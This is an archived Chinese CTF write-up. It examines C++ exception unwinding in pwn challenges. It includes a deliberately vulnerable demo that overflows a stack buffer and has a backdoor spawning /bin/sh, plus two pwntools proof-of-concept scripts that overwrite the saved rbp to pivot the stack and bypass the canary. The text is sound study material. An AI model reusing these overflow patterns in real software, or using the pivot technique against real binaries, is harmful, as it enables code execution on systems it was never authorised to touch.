---
title: C++异常处理机制
author: TKYmax
blog_name: 能打八个攻城狮
blog_url: https://p0ach1l.github.io/
source_url: https://p0ach1l.github.io/2025/09/11/C++%E5%BC%82%E5%B8%B8%E5%A4%84%E7%90%86%E6%9C%BA%E5%88%B6
published_at: '2025-09-11'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags: []
summary: C++异常处理机制探究介绍在 CTF 赛题里，考察 C++ 异常处理并不稀奇，命中点多半出在异常展开（栈回退）阶段的控制流。本篇将沿着 throw → 处理器搜索 → 清理回退（cleanup） → 进入 handler 的流程，把运行库与编译器生成代码如何协同拆解分析，并结合常见漏洞（如劫控制流、栈迁移
  、Canar...
license: 版权归原作者所有
content_hash: sha256:321bc5fa4634eb11ccd68b89ce416d3f3dba178fcab8a5ba55e9ed7ef4b1ad62
---

> **原文标题**：C++异常处理机制
> **作者 / 博客**：TKYmax（[能打八个攻城狮](https://p0ach1l.github.io/)）
> **原文链接**：<https://p0ach1l.github.io/2025/09/11/C++%E5%BC%82%E5%B8%B8%E5%A4%84%E7%90%86%E6%9C%BA%E5%88%B6>
> **发布日期**：2025-09-11 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# C++异常处理机制探究

## 介绍

在 `CTF` 赛题里，考察 `C++` 异常处理并不稀奇，命中点多半出在**异常展开（栈回退）**阶段的控制流。本篇将沿着 `throw → 处理器搜索 → 清理回退（cleanup） → 进入 handler` 的流程，把运行库与编译器生成代码如何协同拆解分析，并结合常见漏洞（如劫控制流、栈迁移 、Canary校验绕过）示范可利用的打点思路。

## 调试分析

调试代码如下

```c++
// advanced_exceptions.cpp
// Build（便于观察回滚/配合 RBP/RET 实验）：
// g++ advanced_exceptions.cpp -o advanced_exceptions -no-pie -fPIC

#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <unistd.h>

struct scope_log {
    const char* tag;
    scope_log(const char* t) : tag(t) { printf("[enter] %s\n", tag); }
    ~scope_log() noexcept { printf("[leave] %s\n", tag); }
};

static void echo_and_check() {
    scope_log g("echo_and_check");

    char small[16] = {0};
    char big[256]  = {0};

    write(1, "input> ", 7);
    ssize_t n = read(0, big, 0x200);
    if (n < 0) {
        perror("read");
        throw "io_error";
    }

    if (n > 0 && big[n - 1] == '\n') {
        big[--n] = 0;
    }

    if ((size_t)n > sizeof(small) - 1) {
        throw "too_long";
    }

    memcpy(small, big, (size_t)n);
    small[n] = 0;

    printf("[ok] got(%zd): \"%s\"\n", n, small);
}

void backdoor()
{
    try
    {
        printf("Congratulations on learning c++ exception handling ");
    }

    catch (const char *s)
    {
        printf("catched the exception: %s\n", s);
        printf("Start executing backdoor functions");
        system("/bin/sh");
    }
}

int main() {
    try {
        scope_log g("main");
        echo_and_check();
        puts("--- fence ---");
        throw 7;
    }

    catch (const char* s) {
        printf("[caught const char*] %s\n", s);
    }

    catch (int v) {
        printf("[caught int] %d\n", v);
    }

    puts("[done]");
    return 0;
}
```

### 异常处理流程探究

程序主要在输入触发异常，然后程序进行异常处理。我们先研究一下异常处理流程。

下面是测试`POC`

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Basic PWN Template - basis Template
Author: p0ach1l
Date: 2025-09-12
description: no description
"""

from pwn import *
from ctypes import *
from LibcSearcher import *
from pwnscript import *

filename = "./advanced_exceptions"
url = ''
gdbscript = '''
  b * 0x40152D
  b * 0x4015C4
'''
set_context(log_level='debug', arch='amd64', os='linux', endian='little', timeout=5)
p = pr(url=url , filename=filename , gdbscript=gdbscript , framepath='')
elf = ELF(filename)

payload = cyclic(0x120 , n = 8)
p.sendafter("input> " , payload)

p.interactive()
```

我们发送`0x120`个字节，触发异常条件，程序会捕捉到异常，然后调用`throw`抛出异常

![image-20250912160736154](./images/01.webp)

接着我们步入到`throw`函数中，运行到`__cxa_throw+54`，发现调用了`_Unwind_RaiseException`。

`_Unwind_RaiseException`这个函数主要作用有两部分：

1. Phase 1：搜索处理器，但是不改变栈帧。

   - 有无可匹配的 `catch`
   - 该帧是否需要跑 **cleanup**（仅清理、不接异常）
2. Phase 2：实际展开，回退栈

   - 遇到有 **cleanup** 的帧 → 跳到该帧的 **cleanup landing pad** 执行析构等，然后由生成代码调用`__Unwind_Resume` 继续展开；
   - 到达匹配的 **catch landing pad** → 把控制权交给你的 `catch` 代码，展开结束。

![image-20250912160930628](./images/02.webp)

我们步入到`_Unwind_RaiseException`函数内部，一直调试到最后阶段，发现`rsp ， rbp`进行了回退，恢复成抛出异常的函数

![image-20250912162218737](./images/03.webp)

然后跳转到`rcx`，我们在`ida`中定位一下，是抛出异常函数的`cleanup`，会调用构析函数，然后调用`_Unwind_Resume`

![image-20250912171311053](./images/04.webp)

我们再跟进`_Unwind_Resume`函数，看看这个函数干了那些事情，经过调试发现，又进行了回退栈帧

![image-20250912171844178](./images/05.webp)

我们继续`ida`跟着`rcx`，指向析构函数。跳转到`catch`模块去匹配参数，如果成功匹配，跳转到对应的处理模块进行处理，如果没有匹配成功，继续执行`_Unwind_Resume`，向上抛出异常，进行栈回退

![image-20250912171950887](./images/06.webp)

### 修改rbp的影响

我们把上面的demo的main函数中的`scope_log`进行注释，目的就是让main函数没有canary插入，而`echo_and_check`函数有

下面是测试`POC`

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Basic PWN Template - basis Template
Author: p0ach1l
Date: 2025-09-12
description: no description
"""

from pwn import *
from ctypes import *
from LibcSearcher import *
from pwnscript import *

filename = "./advanced_exceptions"
url = ''
gdbscript = '''
  b * 0x40152D
  b * 0x4015C4
'''
set_context(log_level='debug', arch='amd64', os='linux', endian='little', timeout=5)
p = pr(url=url , filename=filename , gdbscript=gdbscript , framepath='')
elf = ELF(filename)

bss_addr = 0x00000000004040A8

payload = cyclic(0x120 , n = 8) + p64(bss_addr)
p.sendafter("input> " , payload)

p.interactive()
```

还是和上面分析的一样，我们直接跟踪到进行栈回退操作`_Unwind_Resume`，步入函数，调试最后进行栈回退，我们发现`rbp`因为我们已经修改过，进行回退的时候，就会回退到我们修改的`rbp`

![image-20250912173944387](./images/07.webp)

然后我们继续执行`main`函数中异常处理快，之后`main`函数会正常返回会执行一个`leave ret`,这样就完成了一个栈迁移操作，可以类似的认为，栈回退相当于执行了一次`leave ret`，加上函数自身的`leave ret`，即可完成栈迁移。

![image-20250912181114747](./images/08.webp)

## 漏洞利用

## nepctf
